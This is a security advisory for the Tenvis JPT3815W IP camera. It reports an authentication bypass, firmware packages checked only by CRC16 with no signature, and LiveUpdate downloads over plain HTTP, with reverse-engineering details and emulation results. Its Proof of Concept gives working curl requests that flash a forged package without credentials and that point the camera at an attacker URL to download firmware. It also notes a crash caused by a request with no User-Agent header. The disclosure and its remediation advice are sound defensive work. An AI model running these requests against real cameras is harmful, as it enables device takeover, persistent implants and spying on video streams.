# Tenvis JPT3815W — Unauthenticated firmware flash: HTTP Basic-auth whitelist bypass + unsigned (CRC16-only) upgrade packages

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature), CWE-306 (Missing Authentication for Critical Function), CWE-345 (Insufficient Verification of Data Authenticity) |
| CVSS 3.1 | 9.8 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `IPC_V2.7.24_HW-V2.4_1129.zip` (contains `IPC_TVS_V2.7.24.bin`, V2.7.24 / HW V2.4, built 2013-11-27) |
| SHA-256 | `cf050974f09135272f0f1f9c4836ab568765cd3c71b78654f64ce2206e9ae251` (ZIP), `b7e8176a688ab7a36342fdb424561081977eba20832e251e1651c911f4a09434` (`.bin`) |
| Vendor | Tenvis |
| Firmware ID | B10-04 |
| Report date | 2026-12-29 |

## Summary

The web server of the Tenvis JPT3815W IP camera (Ralink RT5350 SDK, MIPS32LE, `/bin/goahead`, web port 81) accepts
firmware upgrade packages from two endpoints: the upload form `POST /goform/mysys_upgrade_proc` and the LiveUpdate CGI
`/upgrade_status.cgi?op=live_upg&pk=<URL>`. Both are meant to be protected by HTTP Basic authentication, but
`esndt_AccessNOLimit()` skips the login for **any URL containing one of the substrings `.exe`, `img/`, `.txt`,
`checkddns.cgi`** — appending `/img/` to the protected path is enough. The package itself is only checked with
unkeyed checksums (`IPCM` magic, a CRC-16 over the pack with expected value 0, two uImage CRC32 values), so an
attacker who can reach the web port can recompute the CRC16 of any modified package and have it written to the
Kernel and RootFS flash partitions (or, with a type-4 package, the Bootloader) and rebooted into. For both entry
points the bypass and the flashing of a forged package were confirmed in full-system QEMU with the unmodified vendor
rootfs; LiveUpdate additionally downloads the package over plain HTTP.

## Vulnerability Details

Firmware layout: 8-byte vendor header `IPCM` (u16 type: 3 = Kernel+RootFS, 4 = Bootloader), 64-byte uImage header at
+0x08, LZMA kernel at +0x48, SquashFS-LZMA rootfs (vendor magic `shsq`) at +0xE0008, trailing CRC-16 at the end.

**1. Authentication bypass — `bin/goahead` `esndt_AccessNOLimit` @ 0x45e050, called from `websSecurityHandler` @ 0x41d440.**
`websSecurityHandler` returns "allow" as soon as `esndt_AccessNOLimit(url)` is non-zero, and that function is a chain
of `strstr(url, s)` tests. Because the test is a substring match anywhere in the URL, `/upgrade_status.cgi/img/` and
`/goform/mysys_upgrade_proc/img/` are served without credentials. GoAhead still dispatches them: `websFormHandler`
(@0x417ec0) cuts the form name at the third `/`, and CGI handlers are matched by URL prefix (query string kept).

![image](image/1.png)

**2. No signature verification — `CheckImagePackOK` @ 0x45840c / `CheckPackCurrentCRC` @ 0x45831c / `crc_calc16` @ 0x456de0.**
`esndt_upgrade_chkpack` (@0x455984) locates the `IPCM` header in `/var/sys_frm.bin` and calls
`CheckImagePackOK(file, offset, len)`, which calls `CheckPackCurrentCRC(fd, 0, len)`: a 512-byte `read()` loop feeding
`crc_calc16` (CRC-16/X-25, `irda_crc16_table` @ 0x4C9C00, init 0), finally `bne $s1, $s3` against the expected value
**0**. A pack is accepted when the trailing two bytes equal the CRC-16 of everything before them. `CheckFileHead`
(@0x457750) then only checks the `IPCM` magic and `esndt_upgrade_check_kernel` (@0x455150) the uImage magic and the two
CRC32 fields of the header, plus pack size <= `RootFS` partition. `bin/goahead` imports no public-key, HMAC or
certificate primitive (its only hash imports are `MD5Init/Update/Final`, referenced from `websMD5binary`
and not from the upgrade code) and contains no signature / key / certificate-verification string. There is no version or anti-rollback check.
After the checks, `esndt_mtd_write_kenroot` (@0x455cb8) unlocks, erases and writes `Kernel` (first 0xE0000 bytes) and
`RootFS` (the rest); a type-4 pack goes to `Bootloader` through `esndt_mtd_write_bootloader` (@0x455f0c).

![image](image/2.png)

**3. LiveUpdate over plain HTTP — `cgilnk_getUpgradeStatus` @ 0x4568ec, `esndt_upgrade_download` @ 0x454a48.**
`op=set_upgurl&upgurl=<URL>` stores the URL with `nvram_set("upg_url", …)` (factory default
`http://112.124.40.254:808/UpkRecord/check`, string @ 0x4C95CC); `op=live_upg&pk=<URL>` copies the URL into the
upgrade structure and calls `esndt_start_upgrade`. The download is a raw-socket
`GET <path> HTTP/1.0` / `Host:` / `User-Agent: IPCamera ESN` request (format string @ 0x4C96110) with no TLS and no
source binding, so the pack can also be replaced on the wire by a network attacker (the CRC16 is then recomputed).

**Verification notes.** Every address, string and checksum claim above was re-checked against the real files with
`poc/verify_static.py` (50 checks, 0 failed; `emulation_evidence/glm_run/static/`). The official
`IPC_TVS_V2.7.24.bin` has `crc16(pack[:-2]) = 0xd86e` = its trailer and `crc16(whole pack) = 0`, as the code requires.
Corrections to the first static analysis report: (a) the whitelisted substrings are `.exe`, `img/`, `.txt`,
`checkddns.cgi` — `action` is **not** among them, so the bypass suffix is `/img/` (not `/action`); (b)
`etc_ro/web/cgi-bin/upload.cgi` is an ELF binary, not a script; (c) goahead does import MD5 (used by `websMD5binary`,
not by the upgrade code), which does not change the conclusion. New observations: the raw multipart body is written to `/var/sys_frm.bin`
(mode 0666) even when the request is later rejected with 401, and a request **without a `User-Agent` header** makes
`websSecurityHandler` call `strstr(NULL, "CamViewer")` at 0x41d540 and crash the web server (observed in the lab,
`emulation_evidence/glm_run/useragent-crash/`; unauthenticated denial of service, not analysed further).

## Proof of Concept

Attacker model: network access to the camera's web port (81 by default), no credentials, no user interaction.
Scripts are in `poc/` (see `poc/README.md`).

1. Forge a package from the official one (`poc/forge.py`): replace the uImage name field (pack offset 0x28) with
   `PWNED-JPT3815W-B10-04`, recompute the uImage header CRC32 and the trailing vendor CRC16 → `forged_ok.bin`
   (3,530,762 bytes, md5 `df20d2b3117358bfab02b4e2a1fe3168`, 27 bytes differ from the official pack).
   `forged_bad.bin` keeps the stale CRC16 as a negative control.
2. Upload it without credentials (`poc/http_poc.py --target <ip:port> upload --pack forged_ok.bin`):

```sh
curl -s -o /dev/null -w '%{http_code}\n' http://<camera>/upgrade_status.cgi          # 401
curl -s http://<camera>/upgrade_status.cgi/img/                                        # 200, no login
curl -s -o /dev/null -w '%{http_code}\n' -F 'filename=@forged_ok.bin' \
     http://<camera>/goform/mysys_upgrade_proc/img/                                     # 302 -> upgrade starts
curl -s http://<camera>/upgrade_status.cgi/img/ | grep upg_status                       # 2..5, then 6 = done
```

3. Or use LiveUpdate without credentials: `GET /upgrade_status.cgi/img/?op=set_upgurl&upgurl=http://<attacker>/fw.bin`
   answers `ok.`, and `GET /upgrade_status.cgi/img/?op=live_upg&pk=http://<attacker>/fw.bin` makes the camera download
   and flash the package.

## Emulation Verification

Level: **full-system QEMU** (the stock `emu_boot_probe.py` cannot boot this rootfs: its web port is 81, not 80, and
`goahead` needs `/dev/nvram` and `/dev/gpio`; see `emulation_evidence/README_run.md` for the base lab built by the
Codex pass). The vendor rootfs is packed unmodified as an initramfs and booted with
`qemu-system-mipsel -M malta -cpu 24Kf -m 256M -kernel vmlinux-4.19.0-21-4kc-malta … hostfwd=tcp:127.0.0.1:<port>-192.168.1.239:81`.
Lab-only additions (no vendor file changed): an `LD_PRELOAD` device model answering the NVRAM/GPIO/watchdog ioctls and
the MTD ioctls on regular files `/dev/mtd/0..2` instead of SPI NOR, `/proc/mtd` from a lab table, `reboot()` intercepted
so the "flashed" bytes can be hashed, and an observer on the second serial port. Commands:

```sh
bash poc/emu/run_all.sh upload live      # = extract.sh + build.sh + poc_launch.py upload|live
```

Run records: `emulation_evidence/glm_run/upload/` (11:41:53–11:42:56) and `emulation_evidence/glm_run/live/`
(11:36:41–11:37:31), 2026-12-29; each has `transcript.txt` (every request and response), `observer.log`, `console.log`
(vendor stdout), `guest.log`, `run.json`, `qemu.argv`, `lab-early.sh`.

**Web upload — observed** (`![image](image/3_emulation.png)`, `![image](image/4_emulation.png)`):

| Step | Vendor response |
|---|---|
| `GET /`, `GET /upgrade_status.cgi`, `POST /goform/mysys_upgrade_proc` (3.5 MB body, no credentials) | `HTTP/1.1 401 Unauthorized`, `WWW-Authenticate: Basic realm="IPCamera_Web"` |
| `GET /upgrade_status.cgi/img/` (no credentials) | `HTTP/1.1 200 OK`, `var upg_status=0;` |
| `POST /goform/mysys_upgrade_proc/img/` with `forged_bad.bin` | `302 Redirect`, then `upg_status=1; upg_msg='Invalid pack file type!'`; console `Packfile CRC Error 0x0 - 0xb3bd`, `File len 3530762, Offset 135` |
| `POST /goform/mysys_upgrade_proc/img/` with `forged_ok.bin` | `302 Redirect`, `upg_status=6` ("Update done, reboot"); console `To Reboot ....`, `Requesting system reboot` |

![image](image/3_emulation.png)

![image](image/4_emulation.png)

The observer recorded the vendor's own `mtd_write()` calls: `MEMUNLOCK` and 14 + 40 `MEMERASE` calls on `/dev/mtd/1`
(`Kernel`, 0xe0000) and `/dev/mtd/2` (`RootFS`, 0x6e0000), then the data writes. MD5 of the first 917,504 bytes of
`/dev/mtd/1` = `9031d1054e6f6b8f768a4e01ee7a5488` and of the first 2,613,248 bytes of `/dev/mtd/2` =
`a6172081253e3b02b9b226858cf5a5c4`, both equal to the values computed on the host for the payload of `forged_ok.bin`;
the uImage name field in the Kernel partition reads `PWNED-JPT3815W-B10-04`; finally `reboot(RB_AUTO_BOOT)` was called.

**LiveUpdate — observed** (`![image](image/5_emulation.png)`): `GET /upgrade_status.cgi?op=set_upgurl&upgurl=…` → 401;
`GET /upgrade_status.cgi/img/?op=set_upgurl&upgurl=http://192.168.1.239:8080/forged_ok.bin` → `200 OK`, `ok.` and the
status page now shows `upg_live=1`; `…?op=live_upg&pk=<URL>` → `302`. The camera itself connected to the (in-guest,
offline VM) attacker server and sent `GET forged_ok.bin HTTP/1.0` / `Host:192.168.1.239:8080` /
`User-Agent: IPCamera ESN`; the stale-CRC16 package was rejected (`Packfile CRC Error 0x0 - 0xb3bd`,
`Invalid pack file type!`), the forged one was written to Kernel and RootFS with the same MD5 matches, then
`reboot(RB_AUTO_BOOT)`.

![image](image/5_emulation.png)

Static vs. dynamic: the whitelist bypass (medium confidence in the first report) is **confirmed** for both endpoints;
"CRC16 only, recomputable" is **confirmed** (bad pack rejected, forged pack flashed); "LiveUpdate over plain HTTP" is
**confirmed** (request captured). Not verified: persistence after a real reboot of a bootable malicious image (the
forged image differs from the official one only in header bytes), the type-4 Bootloader path, the `upload.cgi` and
USB paths, and the factory default password (stored in a partition that is not part of this image). The flash is
emulated: "written" means the vendor's `mtd_write()` wrote the bytes to the stand-in partitions, not to a real chip.

## Impact

An unauthenticated attacker on the network path to the web interface (LAN, port-forwarded camera, or — for the
LiveUpdate path — anyone who can answer the camera's plain-HTTP download) can replace the camera's firmware, kernel or
bootloader with arbitrary code and has it activated by the vendor's own reboot: full control of the device, its video
and audio streams, stored credentials and its use as a pivot inside the LAN, plus permanent persistence. Old or
third-party firmware can be flashed as well (no anti-rollback). A request without `User-Agent` crashes the web server.

## Suggested Remediation

1. Verify a vendor signature (e.g. an ECDSA/RSA signature over the package checked against a public key stored in the
   bootloader) before writing anything, and refuse unsigned or downgraded packages; never flash the bootloader from an
   unauthenticated web request.
2. Remove the substring whitelist in `esndt_AccessNOLimit` (or restrict it to real static assets with an exact
   prefix match) so `/goform/*` and `/upgrade_status.cgi` always require authentication, and do not trust
   `User-Agent`; add a NULL check for it.
3. Serve LiveUpdate over HTTPS with certificate validation only from a vendor-controlled host, and stop storing
   upload bodies (mode 0666) of requests that failed authentication.

## References

- Firmware URL: http://apps.tenvis.com/Download/JPT3815W/2013/firmware/x.4/IPC_V2.7.24_HW-V2.4_1129.zip
- Firmware ID: B10-04
- `poc/verify_static.py` (static re-verification), `poc/forge.py`, `poc/http_poc.py`, `poc/emu/` (QEMU lab),
  `emulation_evidence/glm_run/` (run records), `emulation_evidence/README_run.md` (base lab)
